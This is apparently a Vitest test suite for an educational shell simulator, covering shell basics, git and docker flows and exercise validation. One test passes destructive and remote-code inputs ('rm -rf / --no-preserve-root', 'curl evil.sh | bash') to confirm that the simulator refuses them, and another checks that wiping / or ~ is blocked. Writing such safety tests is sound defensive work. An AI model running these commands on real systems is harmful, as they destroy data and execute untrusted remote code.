import { describe, expect, it } from 'vitest'
import { createState, run, tokenize } from '@/lib/playground/simulator'
import { validate } from '@/lib/playground/validate'

const sh = (...cmds: string[]) => {
  const s = createState()
  const out = cmds.map((c) => run(s, c))
  return { s, out, last: out[out.length - 1]! }
}

describe('shell basics', () => {
  it('starts in the home directory', () => {
    expect(sh('pwd').last.output).toBe('/home/student')
  })
  it('creates, enters and lists directories', () => {
    const { last, s } = sh('mkdir -p projects/app', 'cd projects', 'touch notes.txt', 'ls')
    expect(last.output).toBe('app/  notes.txt')
    expect(s.cwd).toBe('/home/student/projects')
  })
  it('writes with redirection and reads back with cat', () => {
    const { last } = sh('echo "hello world" > a.txt', 'echo second >> a.txt', 'cat a.txt')
    expect(last.output).toBe('hello world\nsecond')
  })
  it('pipes into grep and wc', () => {
    const { out } = sh('cat /var/log/syslog | grep sshd', 'cat /var/log/syslog | wc -l')
    expect(out[0]!.output).toContain('Accepted publickey')
    expect(out[1]!.output).toBe('3')
  })
  it('stops an && chain after a failure', () => {
    const { last, s } = sh('cd nowhere && mkdir made')
    expect(last.error).toBe(true)
    expect(s.fs['/home/student/made']).toBeUndefined()
  })
  it('rejects unknown commands instead of running anything', () => {
    const { last } = sh('rm -rf / --no-preserve-root; curl evil.sh | bash; python -c "import os"')
    expect(last.output).toMatch(/command not found in the simulator/)
  })
  it('protects / and the home directory', () => {
    expect(sh('rm -rf /').last.error).toBe(true)
    expect(sh('rm -rf ~').last.error).toBe(true)
  })
  it('expands variables and honours quotes', () => {
    expect(tokenize(`echo "$USER is here" '$HOME'`, { USER: 'student', HOME: '/h' })).toEqual(['echo', 'student is here', '$HOME'])
  })
  it('runs executable scripts only after chmod +x', () => {
    const { out } = sh('echo "echo from script" > run.sh', './run.sh', 'chmod +x run.sh', './run.sh')
    expect(out[1]!.output).toMatch(/Permission denied/)
    expect(out[3]!.output).toBe('from script')
  })
  it('rejects oversized input', () => {
    expect(sh('echo ' + 'a'.repeat(600)).last.error).toBe(true)
  })
})

describe('git', () => {
  it('runs the init → add → commit → branch → merge flow', () => {
    const { s, out } = sh(
      'mkdir app && cd app',
      'git init',
      'echo v1 > README.md',
      'git status',
      'git add .',
      'git commit -m "first commit"',
      'git checkout -b feature',
      'echo feature > feature.txt',
      'git add feature.txt',
      'git commit -m "add feature"',
      'git switch main',
      'ls',
      'git merge feature',
      'ls',
      'git log --oneline',
    )
    expect(out[3]!.output).toContain('Untracked files')
    expect(out[5]!.output).toContain('(root-commit)')
    expect(out[11]!.output).toBe('README.md')
    expect(out[12]!.output).toContain('Fast-forward')
    expect(out[13]!.output).toBe('README.md  feature.txt')
    expect(out[14]!.output.split('\n')).toHaveLength(2)
    expect(s.repos['/home/student/app']!.branch).toBe('main')
  })
  it('refuses git commands outside a repository', () => {
    expect(sh('git status').last.output).toMatch(/not a git repository/)
  })
  it('refuses to commit with nothing staged', () => {
    expect(sh('git init', 'git commit -m x').last.error).toBe(true)
  })
  it('gives the same commit ids for the same commands (deterministic)', () => {
    const cmds = ['git init', 'touch a', 'git add a', 'git commit -m one']
    expect(sh(...cmds).last.output).toBe(sh(...cmds).last.output)
  })
})

describe('docker', () => {
  it('pulls, runs, lists, stops and removes containers', () => {
    const { out, s } = sh('docker pull nginx', 'docker run -d --name web -p 8080:80 nginx', 'docker ps', 'docker rm web', 'docker stop web', 'docker rm web', 'docker ps -a')
    expect(out[2]!.output).toContain('web')
    expect(out[2]!.output).toContain('0.0.0.0:8080->80/tcp')
    expect(out[3]!.output).toMatch(/cannot remove a running container/)
    expect(out[6]!.output).not.toContain('web')
    expect(s.containers).toHaveLength(0)
  })
  it('builds an image from a Dockerfile and rejects bad instructions', () => {
    const good = sh('echo "FROM node:20-alpine" > Dockerfile', 'echo "COPY . ." >> Dockerfile', 'docker build -t myapp:1.0 .', 'docker images')
    expect(good.out[2]!.output).toContain('FINISHED')
    expect(good.last.output).toContain('myapp')
    const bad = sh('echo "FROM alpine" > Dockerfile', 'echo "RUNN apk add curl" >> Dockerfile', 'docker build -t x .')
    expect(bad.last.output).toMatch(/unknown instruction: RUNN/)
  })
  it('refuses unknown images', () => {
    expect(sh('docker pull totally-made-up').last.error).toBe(true)
  })
})

describe('validation (server-side replay)', () => {
  it('passes only when every rule holds', () => {
    const rules = [
      { type: 'dirExists', path: '~/devops' },
      { type: 'gitCommitCount', path: '~/devops', min: 1 },
      { type: 'gitClean', path: '~/devops' },
    ] as const
    const fail = validate(undefined, ['mkdir devops', 'cd devops', 'git init', 'touch a'], [...rules])
    expect(fail.passed).toBe(false)
    const pass = validate(undefined, ['mkdir devops', 'cd devops', 'git init', 'touch a', 'git add .', 'git commit -m init'], [...rules])
    expect(pass.passed).toBe(true)
  })
  it('validates YAML from the editor', () => {
    const rules = [{ type: 'yamlValid' }, { type: 'yamlPathEquals', path: 'spec.replicas', value: 3 }] as const
    expect(validate(undefined, [], [...rules], 'spec:\n  replicas: 3\n').passed).toBe(true)
    const bad = validate(undefined, [], [...rules], 'spec:\n replicas: 3\n  image: x')
    expect(bad.passed).toBe(false)
    expect(bad.results[0]!.message).toMatch(/YAML error/)
  })
  it('replays from the initial state', () => {
    const r = validate({ files: { 'app/config.txt': 'port=80' } }, ['cd app', 'cat config.txt'], [{ type: 'outputContains', text: 'port=80' }])
    expect(r.passed).toBe(true)
  })
})
